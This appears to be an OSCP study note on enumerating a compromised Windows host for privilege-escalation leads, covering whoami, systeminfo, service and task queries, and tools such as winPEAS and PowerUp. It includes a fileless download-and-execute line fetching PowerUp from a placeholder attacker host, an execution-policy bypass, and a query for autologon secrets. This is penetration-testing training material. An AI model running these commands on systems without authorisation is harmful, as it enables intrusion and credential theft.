---
title: Windows enumeration (local privesc)
description: Manual and automated enumeration of a Windows host after a foothold —
  identity, system, services, tasks, patches, and software — to generate privilege-escalation leads.
tags:
  - oscp
  - techniques
  - windows
  - privilege-escalation
  - enumeration
---

# Windows enumeration (local privesc)

[[OSCP/05-Windows-Escalation/README|Phase guide]] · [[OSCP/05-Windows-Escalation/Windows-Privilege-Escalation|Privesc overview]] · next: [[OSCP/05-Windows-Escalation/Credential-Harvesting|Credential harvesting]]

First orient the shell, then route the strongest signal to its technique. Manual checks come first; automated tools are lead generators, not proof.

## Identity first

```powershell
whoami /all                              # username, groups, token privileges, integrity level
whoami /priv                             # enabled Se* privileges -> map to Token-Privilege-Abuse
whoami /groups                           # group SIDs; watch for a "deny only" / UAC-filtered Administrators SID
Get-LocalUser; Get-LocalGroup            # local accounts and groups
Get-LocalGroupMember Administrators       # who is local admin
```

## System and patch level

```powershell
systeminfo                                                   # OS build, architecture, domain, hotfixes
wmic qfe get Caption,Description,HotFixID,InstalledOn        # installed hotfixes (kernel-exploit matching)
[Environment]::Is64BitOperatingSystem                        # architecture (payload bitness)
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"   # autologon secrets
```

Feed the OS build + hotfix list to a kernel-exploit matcher (`wesng`, `watson`) and to `searchsploit`.

## Services, tasks, and processes

```powershell
Get-Service | Where-Object {$_.Status -eq 'Running'}         # running services
tasklist /SVC                                                # map processes to services
sc query                                                     # service states
Get-CimInstance win32_service | Select Name,State,PathName,StartName   # service binaries + run-as account
schtasks /query /fo LIST /v                                  # scheduled tasks (owner, action, trigger)
```

Follow any process or service that runs as a **stronger identity** (SYSTEM, admin, a service account). Record its executable, arguments, working directory, and DLL search path — those are the writable-dependency candidates for [[OSCP/05-Windows-Escalation/Service-Abuse|service exploitation]].

## Files, software, and hidden data

```powershell
tree /f C:\Users\                                            # user profile files
dir /a & dir /a:h                                            # include hidden files
Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname   # installed 32-bit apps
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname               # installed 64-bit apps
```

Match installed third-party software and versions to public local-privesc exploits.

## .NET binary analysis

Decompile a custom `.exe`/`.dll` you find to read its logic, hardcoded secrets, or vulnerable calls:

```bash
monodis --output=out.il assembly.exe        # disassemble .NET to IL
ilspycmd -p -o out_dir assembly.exe         # decompile .NET to a C# project
```

## Automated enumeration (lead generation)

```powershell
.\winPEASx64.exe                                                              # broad privesc triage
powershell -ep bypass -c "IEX(gc .\PowerUp.ps1 -Raw); Invoke-AllChecks"       # modifiable services, autoruns, unattend creds, DLL hijacks
IEX(New-Object Net.WebClient).DownloadString('http://<LHOST>/PowerUp.ps1'); Invoke-AllChecks   # fileless
.\Seatbelt.exe -group=all                                                     # host "safety" checks (tokens, creds, patches)
```

| Tool | Use |
|------|-----|
| WinPEAS | Broad automated privesc triage (PEASS-ng) |
| PowerUp / SharpUp | Modifiable services, writable autoruns, unattend creds, DLL-hijack candidates |
| Seatbelt | Grouped host checks — tokens, creds, AV, patches (GhostPack) |
| Watson / wesng | Map missing KB/.NET patches to local exploits |
| BeRoot | Cross-platform misconfiguration finder |
| LOLBAS | Abuse trusted signed binaries ([lolbas-project](https://lolbas-project.github.io/)) |

Treat every automated finding as a hypothesis to confirm by hand before exploiting.

## Where each lead goes

| Signal | Technique note |
|--------|----------------|
| Dangerous `Se*` token privilege | [[OSCP/05-Windows-Escalation/Token-Privilege-Abuse\|Token-privilege abuse]] |
| Weak/unquoted service, DLL search path | [[OSCP/05-Windows-Escalation/Service-Abuse\|Service exploitation]] |
| `AlwaysInstallElevated = 1` | [[OSCP/05-Windows-Escalation/AlwaysInstallElevated\|AlwaysInstallElevated]] |
| Admin token, UAC-filtered | [[OSCP/05-Windows-Escalation/UAC-Bypass\|UAC bypass]] |
| Stored passwords, hashes, hives | [[OSCP/05-Windows-Escalation/Credential-Harvesting\|Credential harvesting]] |
| AV/app-control blocking payloads | [[OSCP/05-Windows-Escalation/AV-EDR-Bypass\|AV/EDR bypass]] |
